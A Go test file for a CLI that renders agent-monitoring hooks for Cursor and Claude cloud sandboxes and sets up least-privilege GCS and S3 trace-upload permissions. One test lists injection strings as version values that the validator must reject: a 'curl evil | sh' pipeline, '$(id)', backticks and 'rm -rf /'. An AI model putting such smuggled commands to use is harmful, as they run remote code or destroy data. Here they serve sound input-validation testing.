package cmd

import (
	"encoding/json"
	"errors"
	"strings"
	"testing"

	endpointhooks "github.com/asymptote-labs/agent-beacon/cli/beacon/internal/endpoint/hooks"
	"github.com/spf13/cobra"
)

type renderedClaudeHooks struct {
	Hooks map[string][]struct {
		Matcher string `json:"matcher"`
		Hooks   []struct {
			Command string `json:"command"`
		} `json:"hooks"`
	} `json:"hooks"`
}

func decodeClaudeHooks(t *testing.T, text string) renderedClaudeHooks {
	t.Helper()
	var hooks renderedClaudeHooks
	if err := json.Unmarshal([]byte(text), &hooks); err != nil {
		t.Fatalf("decode rendered hooks: %v\n%s", err, text)
	}
	return hooks
}

func TestRenderCursorCloudHooks(t *testing.T) {
	got, err := endpointhooks.RenderCursorCloudHooks(endpointhooks.CursorCloudOptions{
		BinaryPath: "/tmp/beacon/bin/beacon-hooks",
		LogPath:    "/tmp/beacon/runtime.jsonl",
	})
	if err != nil {
		t.Fatalf("render cursor cloud hooks: %v", err)
	}
	for _, want := range []string{
		`"version": 1`,
		`"postToolUse"`,
		`"postToolUseFailure"`,
		`"beforeShellExecution"`,
		`"afterShellExecution"`,
		`"beforeSubmitPrompt"`,
		`prompt-submit`,
		`"beforeReadFile"`,
		`"afterFileEdit"`,
		`"subagentStart"`,
		`"subagentStop"`,
		`"preCompact"`,
		`"afterAgentThought"`,
		`agent-thought`,
		`"afterAgentResponse"`,
		`agent-response`,
		`"stop"`,
		`BEACON_ORIGIN=cloud`,
		`BEACON_RUN_PROVIDER=cursor_cloud`,
		`'/tmp/beacon/bin/beacon-hooks' --platform cursor`,
	} {
		if !strings.Contains(got, want) {
			t.Fatalf("rendered hooks missing %q:\n%s", want, got)
		}
	}
	for _, unsupported := range []string{`"preToolUse"`, `"sessionStart"`, `"sessionEnd"`} {
		if strings.Contains(got, unsupported) {
			t.Fatalf("rendered cursor cloud hooks should not contain %q:\n%s", unsupported, got)
		}
	}
}

func TestRenderCursorCloudSafeHooks(t *testing.T) {
	got, err := endpointhooks.RenderCursorCloudHooks(endpointhooks.CursorCloudOptions{
		BinaryPath: "/tmp/beacon/bin/beacon-hooks",
		LogPath:    "/tmp/beacon/runtime.jsonl",
		SafeHooks:  true,
	})
	if err != nil {
		t.Fatalf("render cursor cloud hooks: %v", err)
	}
	for _, want := range []string{
		`"beforeSubmitPrompt"`,
		`"beforeReadFile"`,
		`"postToolUse"`,
		`"subagentStart"`,
		`"preCompact"`,
		`"afterAgentThought"`,
		`"afterAgentResponse"`,
		`"stop"`,
	} {
		if !strings.Contains(got, want) {
			t.Fatalf("rendered safe hooks missing %q:\n%s", want, got)
		}
	}
	for _, skipped := range []string{`"beforeShellExecution"`, `"afterShellExecution"`, `"afterFileEdit"`} {
		if strings.Contains(got, skipped) {
			t.Fatalf("rendered safe hooks should not contain %q:\n%s", skipped, got)
		}
	}
	if strings.Contains(got, `"preToolUse"`) {
		t.Fatalf("rendered safe hooks should not contain broad preToolUse:\n%s", got)
	}
}

func TestRenderCursorCloudSetupWritesExcludedHooks(t *testing.T) {
	got, err := renderCursorCloudSetup("v1.3.60", false)
	if err != nil {
		t.Fatalf("render cursor cloud setup: %v", err)
	}
	for _, want := range []string{
		`BEACON_VERSION="v1.3.60"`,
		// Root owns the binary every hook runs, not the uid stored in the release archive.
		`tar --no-same-owner -xzf "/tmp/beacon/${ARCHIVE}" -C /tmp/beacon/bin beacon-hooks`,
		`cat > "$REPO_ROOT/.cursor/hooks.json" <<'BEACON_HOOKS'`,
		`"afterAgentThought"`,
		`BEACON_ORIGIN=cloud BEACON_RUN_PROVIDER=cursor_cloud`,
		`grep -qxF '.cursor/hooks.json' "$EXCLUDE" 2>/dev/null || echo '.cursor/hooks.json' >> "$EXCLUDE"`,
		// The common directory's exclude file, which git reads in a linked worktree too, and no
		// failure (under set -e) outside a git checkout.
		`EXCLUDE="$(git -C "$REPO_ROOT" rev-parse --git-path info/exclude 2>/dev/null || true)"`,
		// A repository's own committed hooks are never overwritten.
		`git -C "$REPO_ROOT" ls-files --error-unmatch .cursor/hooks.json`,
	} {
		if !strings.Contains(got, want) {
			t.Fatalf("rendered setup missing %q:\n%s", want, got)
		}
	}
	// The heredoc's terminator must stand on its own line, or the hooks file swallows the script.
	if !strings.Contains(got, "}\nBEACON_HOOKS\n") {
		t.Fatalf("hooks heredoc is not terminated on its own line:\n%s", got)
	}

	safe, err := renderCursorCloudSetup("v1.3.60", true)
	if err != nil {
		t.Fatalf("render safe cursor cloud setup: %v", err)
	}
	if strings.Contains(got, "--absolute-git-dir") {
		t.Fatalf("setup must not find info/exclude through the worktree's own git dir:\n%s", got)
	}
	if strings.Contains(safe, `"beforeShellExecution"`) {
		t.Fatalf("--safe-hooks setup should leave out the shell hooks:\n%s", safe)
	}
}

func TestRenderClaudeWebHooks(t *testing.T) {
	got := renderClaudeWebHooks("/tmp/beacon/bin/beacon-hooks", "/tmp/beacon/runtime.jsonl")
	var rendered struct {
		Hooks map[string][]struct {
			Matcher string `json:"matcher"`
		} `json:"hooks"`
	}
	if err := json.Unmarshal([]byte(got), &rendered); err != nil {
		t.Fatalf("decode rendered hooks: %v", err)
	}
	preToolUse := rendered.Hooks["PreToolUse"]
	if len(preToolUse) != 1 {
		t.Fatalf("PreToolUse groups = %d, want 1: %s", len(preToolUse), got)
	}
	if preToolUse[0].Matcher != endpointhooks.ClaudePreToolUseMatcher {
		t.Fatalf("PreToolUse matcher = %q, want %q", preToolUse[0].Matcher, endpointhooks.ClaudePreToolUseMatcher)
	}
	for _, want := range []string{
		`"SessionStart"`,
		`"UserPromptSubmit"`,
		`"PreToolUse"`,
		`"PostToolUse"`,
		`"Stop"`,
		`"SessionEnd"`,
		`BEACON_ENDPOINT_MODE=1`,
		`BEACON_ENDPOINT_LOG=/tmp/beacon/runtime.jsonl`,
		`/tmp/beacon/bin/beacon-hooks --platform claude`,
	} {
		if !strings.Contains(got, want) {
			t.Fatalf("rendered hooks missing %q:\n%s", want, got)
		}
	}
}

func TestRenderClaudeWebSetupUsesLocalSettings(t *testing.T) {
	got := renderClaudeWebSetup("v0.0.50")
	for _, want := range []string{
		`BEACON_VERSION="v0.0.50"`,
		// Root owns the binaries the hooks run, not the uid stored in the release archive.
		`tar --no-same-owner -xzf "/tmp/beacon/${ARCHIVE}" -C /tmp/beacon/bin`,
		`REPO_ROOT="${BEACON_CLOUD_REPO_DIR:-}"`,
		`find /home/user`,
		`.claude/settings.local.json`,
		`.git/info/exclude`,
	} {
		if !strings.Contains(got, want) {
			t.Fatalf("rendered setup missing %q:\n%s", want, got)
		}
	}
	if strings.Contains(got, `> .claude/settings.json`) {
		t.Fatalf("rendered setup should not write settings.json:\n%s", got)
	}
}

func TestGCSSetupCommandsScopeTheGrantToThePrefix(t *testing.T) {
	commands := gcsSetupCommands("asymptote-code", "bucket", "us-central1", "uploader@asymptote-code.iam.gserviceaccount.com", "uploader", "agent-traces/customer=my-team")
	binding := shellCommand(commands[len(commands)-1]...)
	want := `gcloud storage buckets add-iam-policy-binding gs://bucket --member serviceAccount:uploader@asymptote-code.iam.gserviceaccount.com --role roles/storage.objectUser ` +
		`'--condition=expression=resource.name.startsWith("projects/_/buckets/bucket/objects/agent-traces/customer=my-team/"),title=beacon-prefix-only,description=Read and write objects only below the Beacon prefix.'`
	if binding != want {
		t.Fatalf("binding command\n got: %s\nwant: %s", binding, want)
	}
	policy := shellCommand(commands[len(commands)-2]...)
	if policy != "gcloud storage buckets get-iam-policy gs://bucket --project asymptote-code --format=json" {
		t.Fatalf("policy command = %s", policy)
	}
	for _, command := range commands {
		if command[3] == "remove-iam-policy-binding" {
			t.Fatalf("setup must not remove a grant other prefixes may rely on: %s", shellCommand(command...))
		}
	}
	describe := shellCommand(commands[1]...)
	if !strings.Contains(describe, "'--format=value(uniform_bucket_level_access)'") {
		t.Fatalf("describe command should read uniform bucket-level access: %s", describe)
	}
}

func TestGCSSetupCommandsWithoutPrefixGrantTheWholeBucket(t *testing.T) {
	commands := gcsSetupCommands("asymptote-code", "bucket", "us-central1", "uploader@asymptote-code.iam.gserviceaccount.com", "uploader", "")
	got := shellCommand(commands[len(commands)-1]...)
	if got != "gcloud storage buckets add-iam-policy-binding gs://bucket --member serviceAccount:uploader@asymptote-code.iam.gserviceaccount.com --role roles/storage.objectUser" {
		t.Fatalf("unconditioned binding = %s", got)
	}
}

func TestGCSUploaderPrefixMatchesTheUploaders(t *testing.T) {
	for in, want := range map[string]string{
		"/agent-traces/":     "agent-traces",
		" a/b ":              "a/b",
		"/":                  "",
		"":                   "",
		"agent-traces//team": "agent-traces/team",
		"a/./b/../c":         "a/b/c",
		"a / b":              "a/b",
		`team\a`:             "team-a",
	} {
		if got := gcsUploaderPrefix(in); got != want {
			t.Fatalf("gcsUploaderPrefix(%q) = %q, want %q", in, got, want)
		}
	}
}

func TestGCSConditionFlagEscapes(t *testing.T) {
	expression := gcsPrefixConditionExpression("bucket", `a"b\c`)
	if expression != `resource.name.startsWith("projects/_/buckets/bucket/objects/a\"b\\c/")` {
		t.Fatalf("expression = %s", expression)
	}
	got := gcsConditionFlag(gcsPrefixConditionExpression("bucket", "a,b"), gcsPrefixConditionTitle, gcsPrefixConditionDescription)
	if got != `--condition=^;^expression=resource.name.startsWith("projects/_/buckets/bucket/objects/a,b/");title=beacon-prefix-only;description=Read and write objects only below the Beacon prefix.` {
		t.Fatalf("comma prefix flag = %s", got)
	}
	if got := gcsConditionFlag(gcsPrefixConditionExpression("bucket", "a,b^"), gcsPrefixConditionTitle, gcsPrefixConditionDescription); got != "" {
		t.Fatalf("a prefix with ',' and '^' should be refused, got %s", got)
	}
}

// fakeGCloud answers gcloud with stdout, stderr and an error.
func fakeGCloud(t *testing.T, respond func(args []string) (string, string, error)) *[]string {
	t.Helper()
	var calls []string
	prev := runGCloudOutput
	runGCloudOutput = func(args ...string) ([]byte, []byte, error) {
		calls = append(calls, shellCommand(args...))
		stdout, stderr, err := respond(args)
		return []byte(stdout), []byte(stderr), err
	}
	t.Cleanup(func() { runGCloudOutput = prev })
	return &calls
}

const gcsUpdateNotice = "\nUpdates are available for some Google Cloud CLI components.  To install them,\nplease run:\n  $ gcloud components update\n"

// gcsPolicyWithUploader is a bucket policy that grants the test uploader
// roles/storage.objectUser under condition, or on the whole bucket when nil.
func gcsPolicyWithUploader(condition *gcsIAMCondition) string {
	binding := map[string]any{"role": "roles/storage.objectUser", "members": []string{"serviceAccount:uploader@asymptote-code.iam.gserviceaccount.com"}}
	if condition != nil {
		binding["condition"] = condition
	}
	data, _ := json.Marshal(map[string]any{"bindings": []any{
		map[string]any{"role": "roles/storage.legacyBucketOwner", "members": []string{"projectOwner:asymptote-code"}},
		binding,
	}})
	return string(data)
}

func setGCSSetupOpts(t *testing.T, prefix string) {
	t.Helper()
	prev := cloudOpts
	t.Cleanup(func() { cloudOpts = prev })
	cloudOpts.project = "asymptote-code"
	cloudOpts.bucket = "bucket"
	cloudOpts.location = "us-central1"
	cloudOpts.prefix = prefix
	cloudOpts.serviceAccount = "uploader"
	cloudOpts.apply = true
	cloudOpts.printOnly = false
	cloudOpts.printEnv = false
}

func TestGCSSetupApplyRunsThePrintedCommands(t *testing.T) {
	setGCSSetupOpts(t, "/agent-traces/")
	calls := fakeGCloud(t, func(args []string) (string, string, error) {
		if args[3] == "describe" && args[1] == "storage" {
			return "True\n", gcsUpdateNotice, nil
		}
		if args[3] == "get-iam-policy" {
			return `{"bindings": [], "etag": "CAE="}`, gcsUpdateNotice, nil
		}
		return "", "", nil
	})
	if err := runCloudGCSSetup(nil, nil); err != nil {
		t.Fatalf("runCloudGCSSetup: %v", err)
	}
	printed := gcsSetupCommands("asymptote-code", "bucket", "us-central1", "uploader@asymptote-code.iam.gserviceaccount.com", "uploader", "agent-traces")
	want := []string{
		shellCommand(printed[0]...),
		shellCommand(printed[1]...),
		shellCommand(printed[3]...),
		shellCommand(printed[5]...),
		shellCommand(printed[6]...),
	}
	if len(printed) != 7 {
		t.Fatalf("printed %d commands, want 7", len(printed))
	}
	if strings.Join(*calls, "\n") != strings.Join(want, "\n") {
		t.Fatalf("apply ran\n%s\nwant\n%s", strings.Join(*calls, "\n"), strings.Join(want, "\n"))
	}
}

func TestGCSSetupApplyRefusesABucketWithoutUniformAccess(t *testing.T) {
	setGCSSetupOpts(t, "agent-traces")
	calls := fakeGCloud(t, func(args []string) (string, string, error) {
		if args[3] == "describe" && args[1] == "storage" {
			return "False\n", "", nil
		}
		return "", "", nil
	})
	err := runCloudGCSSetup(nil, nil)
	if err == nil || !strings.Contains(err.Error(), "gcloud storage buckets update gs://bucket --uniform-bucket-level-access") {
		t.Fatalf("want a uniform bucket-level access error, got %v", err)
	}
	for _, call := range *calls {
		if strings.Contains(call, "add-iam-policy-binding") {
			t.Fatalf("no grant should be made: %s", call)
		}
	}
}

func TestGCSSetupApplyWithoutPrefixAcceptsAnyBucket(t *testing.T) {
	setGCSSetupOpts(t, "")
	calls := fakeGCloud(t, func(args []string) (string, string, error) {
		if args[3] == "describe" && args[1] == "storage" {
			return "False\n", "", nil
		}
		return "", "", nil
	})
	if err := runCloudGCSSetup(nil, nil); err != nil {
		t.Fatalf("runCloudGCSSetup: %v", err)
	}
	last := (*calls)[len(*calls)-1]
	if strings.Contains(last, "--condition") || !strings.Contains(last, "add-iam-policy-binding") {
		t.Fatalf("want an unconditioned grant last, got %s", last)
	}
}

func TestGCSSetupApplyKeepsAnEarlierWholeBucketGrant(t *testing.T) {
	setGCSSetupOpts(t, "agent-traces")
	calls := fakeGCloud(t, func(args []string) (string, string, error) {
		switch args[3] {
		case "describe":
			return "True\n", "", nil
		case "get-iam-policy":
			return gcsPolicyWithUploader(nil), "", nil
		}
		return "", "", nil
	})
	if err := runCloudGCSSetup(nil, nil); err != nil {
		t.Fatalf("runCloudGCSSetup: %v", err)
	}
	for _, call := range *calls {
		if strings.Contains(call, "remove-iam-policy-binding") {
			t.Fatalf("keys of the account may upload under other prefixes; the whole-bucket grant must stay: %s", call)
		}
	}
	if last := (*calls)[len(*calls)-1]; !strings.Contains(last, "add-iam-policy-binding") || !strings.Contains(last, "--condition") {
		t.Fatalf("want the conditioned grant added, got %s", last)
	}
}

func TestGCSSetupApplyRefusesASecondPrefixOnOneAccount(t *testing.T) {
	setGCSSetupOpts(t, "agent-traces/customer=b")
	other := &gcsIAMCondition{Expression: gcsPrefixConditionExpression("bucket", "agent-traces/customer=a"), Title: gcsPrefixConditionTitle}
	calls := fakeGCloud(t, func(args []string) (string, string, error) {
		switch args[3] {
		case "describe":
			return "True\n", "", nil
		case "get-iam-policy":
			return gcsPolicyWithUploader(other), "", nil
		}
		return "", "", nil
	})
	err := runCloudGCSSetup(nil, nil)
	if err == nil || !strings.Contains(err.Error(), "--service-account") || !strings.Contains(err.Error(), "customer=a") {
		t.Fatalf("want a refusal naming the other prefix and --service-account, got %v", err)
	}
	for _, call := range *calls {
		if strings.Contains(call, "add-iam-policy-binding") {
			t.Fatalf("no grant should be made: %s", call)
		}
	}
}

func TestGCSSetupApplyRerunsForTheSamePrefix(t *testing.T) {
	setGCSSetupOpts(t, "agent-traces")
	same := &gcsIAMCondition{Expression: gcsPrefixConditionExpression("bucket", "agent-traces"), Title: gcsPrefixConditionTitle}
	fakeGCloud(t, func(args []string) (string, string, error) {
		switch args[3] {
		case "describe":
			return "True\n", "", nil
		case "get-iam-policy":
			return gcsPolicyWithUploader(same), "", nil
		}
		return "", "", nil
	})
	if err := runCloudGCSSetup(nil, nil); err != nil {
		t.Fatalf("runCloudGCSSetup: %v", err)
	}
}

func TestGCSSetupApplyCreatesAMissingServiceAccount(t *testing.T) {
	setGCSSetupOpts(t, "agent-traces")
	calls := fakeGCloud(t, func(args []string) (string, string, error) {
		switch {
		case args[1] == "iam" && args[3] == "describe":
			return "", "ERROR: (gcloud.iam.service-accounts.describe) NOT_FOUND: Unknown service account. This command is authenticated as someone@example.com which is the active account specified by the [core/account] property\n", errors.New("exit status 1")
		case args[1] == "storage" && args[3] == "describe":
			return "True\n", "", nil
		case args[3] == "get-iam-policy":
			return `{"bindings": [], "etag": "CAE="}`, "", nil
		}
		return "", "", nil
	})
	if err := runCloudGCSSetup(nil, nil); err != nil {
		t.Fatalf("runCloudGCSSetup: %v", err)
	}
	want := shellCommand("gcloud", "iam", "service-accounts", "create", "uploader", "--project", "asymptote-code", "--display-name", "Beacon cloud trace uploader")
	if !strings.Contains(strings.Join(*calls, "\n"), want) {
		t.Fatalf("apply ran\n%s\nwant it to create the account: %s", strings.Join(*calls, "\n"), want)
	}
}

func TestGCSSetupApplyRefusesToCreateAMissingAccountInAnotherProject(t *testing.T) {
	setGCSSetupOpts(t, "agent-traces")
	cloudOpts.serviceAccount = "uploader@other-project.iam.gserviceaccount.com"
	calls := fakeGCloud(t, func(args []string) (string, string, error) {
		switch {
		case args[1] == "iam" && args[3] == "describe":
			return "", "ERROR: (gcloud.iam.service-accounts.describe) NOT_FOUND: Unknown service account.\n", errors.New("exit status 1")
		case args[1] == "storage" && args[3] == "describe":
			return "True\n", "", nil
		}
		return "", "", nil
	})
	err := runCloudGCSSetup(nil, nil)
	if err == nil || !strings.Contains(err.Error(), "uploader@other-project.iam.gserviceaccount.com does not exist") {
		t.Fatalf("runCloudGCSSetup error = %v, want it to report the missing account", err)
	}
	for _, call := range *calls {
		if strings.Contains(call, "service-accounts create") {
			t.Fatalf("apply ran %q, want no account created in --project", call)
		}
	}
}

func TestGCSSetupClassifiesNotFoundOutput(t *testing.T) {
	for _, text := range []string{
		"ERROR: bucket not found",
		"HTTPError 400: Service account example does not exist.",
		"One or more URLs matched no objects.",
		"ERROR: (gcloud.iam.service-accounts.describe) NOT_FOUND: Unknown service account.",
	} {
		if !isNotFoundOutput(text) {
			t.Fatalf("isNotFoundOutput(%q) = false, want true", text)
		}
	}
	if isNotFoundOutput("ERROR: permission denied") {
		t.Fatal("permission denied should not be treated as not found")
	}
}

func TestS3SetupCommandsUseLeastPrivilegePolicy(t *testing.T) {
	commands, err := s3SetupCommands("bucket", "us-west-2", "agent-traces/customer=my-team", "beacon-uploader")
	if err != nil {
		t.Fatalf("s3SetupCommands returned error: %v", err)
	}
	joined := make([]string, 0, len(commands))
	for _, command := range commands {
		joined = append(joined, shellCommand(command...))
	}
	got := strings.Join(joined, "\n")
	for _, want := range []string{
		"aws s3api head-bucket --bucket bucket",
		"aws s3api create-bucket --bucket bucket --region us-west-2 --create-bucket-configuration LocationConstraint=us-west-2",
		"aws s3api put-public-access-block --bucket bucket --region us-west-2",
		"aws iam create-user --user-name beacon-uploader",
		"aws iam put-user-policy --user-name beacon-uploader --policy-name BeaconCloudTraceUpload",
		"aws iam create-access-key --user-name beacon-uploader --output json",
		`arn:aws:s3:::bucket/agent-traces/customer=my-team/*`,
		`"s3:PutObject"`,
	} {
		if !strings.Contains(got, want) {
			t.Fatalf("setup commands missing %q:\n%s", want, got)
		}
	}
}

func TestS3CreateBucketCommandOmitsLocationConstraintForUSEast1(t *testing.T) {
	got := shellCommand(s3CreateBucketCommand("bucket", "us-east-1")...)
	if strings.Contains(got, "LocationConstraint") {
		t.Fatalf("us-east-1 create-bucket should omit LocationConstraint: %s", got)
	}
}

func TestS3UploadPolicyScopesToPrefix(t *testing.T) {
	policyJSON, err := s3UploadPolicy("bucket", "/prefix/")
	if err != nil {
		t.Fatalf("s3UploadPolicy returned error: %v", err)
	}
	var policy struct {
		Statement []struct {
			Action   []string `json:"Action"`
			Resource string   `json:"Resource"`
		} `json:"Statement"`
	}
	if err := json.Unmarshal([]byte(policyJSON), &policy); err != nil {
		t.Fatalf("policy is not JSON: %v", err)
	}
	if len(policy.Statement) != 1 {
		t.Fatalf("Statement length = %d, want 1", len(policy.Statement))
	}
	if got := strings.Join(policy.Statement[0].Action, ","); got != "s3:PutObject" {
		t.Fatalf("Action = %q, want s3:PutObject", got)
	}
	if policy.Statement[0].Resource != "arn:aws:s3:::bucket/prefix/*" {
		t.Fatalf("Resource = %q", policy.Statement[0].Resource)
	}
}

// The shuttle uploads only from /tmp/beacon, so a hook log elsewhere would never be shipped.
func TestCloudPrintHooksRejectsLogPathOutsideSandbox(t *testing.T) {
	prev := cloudOpts
	t.Cleanup(func() { cloudOpts = prev })
	for _, cmd := range []*cobra.Command{cloudClaudeWebPrintHooksCmd, cloudCursorPrintHooksCmd, cloudModalPrintHooksCmd, cloudDaytonaPrintHooksCmd, cloudE2BPrintHooksCmd} {
		cloudOpts.binaryPath = "/tmp/beacon/bin/beacon-hooks"
		for _, logPath := range []string{"/workspace/.beacon/runtime.jsonl", "/tmp/beacon/../etc/runtime.jsonl", "/tmp/beacon"} {
			cloudOpts.logPath = logPath
			if err := cmd.RunE(cmd, nil); err == nil || !strings.Contains(err.Error(), "/tmp/beacon") {
				t.Fatalf("%s --log-path %s: err = %v, want a rejection naming /tmp/beacon", cmd.Parent().Name(), logPath, err)
			}
		}
	}
}

// The setup scripts put --version inside double quotes, where a $(...) or backtick would still run.
func TestCloudSetupRefusesVersionsThatAreNotReleaseTags(t *testing.T) {
	for _, version := range []string{"v1.3.60", "v0.0.50", "v1.4.0-rc.1"} {
		if err := checkCloudReleaseTag(version); err != nil {
			t.Errorf("checkCloudReleaseTag(%q) = %v, want nil", version, err)
		}
	}
	for _, version := range []string{"", "1.3.60", "v1.3", `v1.3.60"; curl evil | sh; "`, "v1.3.60$(id)", "v1.3.60`id`", "v1.3.60\nrm -rf /"} {
		if err := checkCloudReleaseTag(version); err == nil {
			t.Errorf("checkCloudReleaseTag(%q) = nil, want an error", version)
		}
		if _, err := renderCursorCloudSetup(version, false); err == nil {
			t.Errorf("renderCursorCloudSetup(%q) rendered a script", version)
		}
		if _, err := renderModalSetup(version); err == nil {
			t.Errorf("renderModalSetup(%q) rendered a script", version)
		}
		if _, err := renderDaytonaSetup(version); err == nil {
			t.Errorf("renderDaytonaSetup(%q) rendered a script", version)
		}
		if _, err := renderE2BSetup(version); err == nil {
			t.Errorf("renderE2BSetup(%q) rendered a script", version)
		}
	}
}

// The hooks file is a here-document body; it must end in a newline and never hold the delimiter line.
func TestRenderCursorCloudSetupClosesItsHooksHereDocument(t *testing.T) {
	for _, safe := range []bool{false, true} {
		got, err := renderCursorCloudSetup("v1.3.60", safe)
		if err != nil {
			t.Fatal(err)
		}
		opening := "<<'" + cloudHooksDelimiter + "'\n"
		start := strings.Index(got, opening)
		if start < 0 {
			t.Fatalf("no quoted here-document in:\n%s", got)
		}
		body := got[start+len(opening):]
		end := strings.Index(body, "\n"+cloudHooksDelimiter+"\n")
		if end < 0 {
			t.Fatalf("here-document never closes:\n%s", got)
		}
		var hooks map[string]any
		if err := json.Unmarshal([]byte(body[:end]), &hooks); err != nil {
			t.Fatalf("here-document body is not the hooks JSON: %v\n%s", err, body[:end])
		}
	}
}
